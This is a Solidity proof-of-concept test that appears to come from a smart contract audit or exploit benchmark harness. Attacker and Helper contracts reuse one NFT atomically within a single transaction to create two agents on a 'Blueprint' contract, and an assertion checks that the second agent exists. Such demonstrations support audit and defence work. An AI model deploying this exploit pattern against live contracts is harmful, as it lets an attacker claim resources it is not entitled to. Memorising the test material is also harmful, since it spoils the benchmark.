// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprint_594_L01_r3 {
    function createAgentWithNFT(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

interface INFT_594_L01_r3 {
    function transferFrom(address from, address to, uint256 tokenId) external;
}

interface IHelper_594_L01_r3 {
    function create(address blueprint, bytes32 projectId, uint256 tokenId) external;
}

contract MiniNFT_594_L01_r3 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == from, "not owner");
        ownerOf[tokenId] = to;
    }
}

contract Attacker_594_L01_r3 {
    function attack(
        address blueprint,
        address nft,
        uint256 tokenId,
        bytes32 p1,
        bytes32 p2,
        address helper
    ) external {
        IBlueprint_594_L01_r3(blueprint).createAgentWithNFT(p1, "proposal1", address(0), "https://x", tokenId);
        INFT_594_L01_r3(nft).transferFrom(address(this), helper, tokenId);
        IHelper_594_L01_r3(helper).create(blueprint, p2, tokenId);
    }
}

contract Helper_594_L01_r3 {
    function create(address blueprint, bytes32 projectId, uint256 tokenId) external {
        IBlueprint_594_L01_r3(blueprint).createAgentWithNFT(projectId, "proposal2", address(0), "https://x", tokenId);
    }
}

contract Exploit_594_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MiniNFT_594_L01_r3 nft = new MiniNFT_594_L01_r3();
        Attacker_594_L01_r3 attacker = new Attacker_594_L01_r3();
        Helper_594_L01_r3 helper = new Helper_594_L01_r3();

        nft.mint(address(attacker), 1);
        blueprint.setNFTContractAddress(address(nft));

        _attacker(address(attacker));
        _attacker(address(helper));
        _protocol(address(blueprint));

        bytes32 p1 = keccak256("project1");
        bytes32 p2 = keccak256("project2");

        attacker.attack(address(blueprint), address(nft), 1, p1, p2, address(helper));

        assertEq(
            blueprint.getLatestUserProjectID(address(helper)),
            p2,
            "atomic NFT reuse did not create a second agent"
        );
    }
}
